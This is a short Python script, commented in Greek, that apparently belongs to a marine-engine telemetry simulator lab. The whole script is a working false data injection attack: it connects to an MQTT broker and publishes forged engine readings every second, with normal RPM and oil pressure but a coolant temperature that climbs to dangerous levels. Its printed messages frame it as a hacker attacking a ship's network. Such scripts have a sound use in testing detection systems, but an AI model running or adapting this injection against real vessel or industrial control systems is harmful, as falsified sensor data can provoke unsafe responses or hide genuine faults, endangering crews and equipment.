import time
import json
import random
import paho.mqtt.client as mqtt

# --- ΡΥΘΜΙΣΕΙΣ MQTT (Ίδιες με τον Simulator) ---
MQTT_BROKER = "localhost" 
MQTT_PORT = 1883
MQTT_TOPIC = "marine/vessel1/engine/cat_c32/telemetry"

def main():
    # Σύνδεση στον ίδιο Broker
    client = mqtt.Client(callback_api_version=mqtt.CallbackAPIVersion.VERSION2)
    
    print(f"[*] Προετοιμασία κυβερνοεπίθεσης στον Broker: {MQTT_BROKER}...")
    try:
        client.connect(MQTT_BROKER, MQTT_PORT, 60)
        print("[+] Ο Hacker συνδέθηκε επιτυχώς στο δίκτυο του πλοίου!")
    except Exception as e:
        print(f"[-] Αποτυχία σύνδεσης: {e}")
        return

    client.loop_start()

    print(f"[*] Έναρξη False Data Injection στο topic: {MQTT_TOPIC}")
    print("Πίεσε Ctrl+C για να σταματήσεις την επίθεση.\n")

    fake_temp = 98.0 # Ξεκινάει ήδη από ψηλή θερμοκρασία

    try:
        while True:
            # Ο hacker στέλνει φυσιολογικές στροφές αλλά ψεύτικη, επικίνδυνη θερμοκρασία
            fake_rpm = 1200.0 + random.uniform(-5, 5)
            fake_oil = 4.15 + random.uniform(-0.05, 0.05)
            
            # Η θερμοκρασία αυξάνεται τεχνητά σε κάθε δευτερόλεπτο (Linear Drift)
            fake_temp += random.uniform(0.5, 1.5)
            if fake_temp > 120.0: 
                fake_temp = 115.0 # Ταβάνι στην κακόβουλη τιμή
                
            payload = {
                "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
                "engine_status": "RUNNING",
                "rpm": round(fake_rpm, 2),
                "coolant_temp_C": round(fake_temp, 2), # INJECTED DATA
                "oil_pressure_bar": round(fake_oil, 2)
            }
            
            json_payload = json.dumps(payload)
            
            # Injection!
            client.publish(MQTT_TOPIC, json_payload)
            print(f"[INJECTED] {json_payload}")
            
            time.sleep(1) # Εμβολισμός δεδομένων κάθε δευτερόλεπτο
            
    except KeyboardInterrupt:
        print("\n[*] Διακοπή επίθεσης...")
        client.loop_stop()
        client.disconnect()

if __name__ == "__main__":
    main()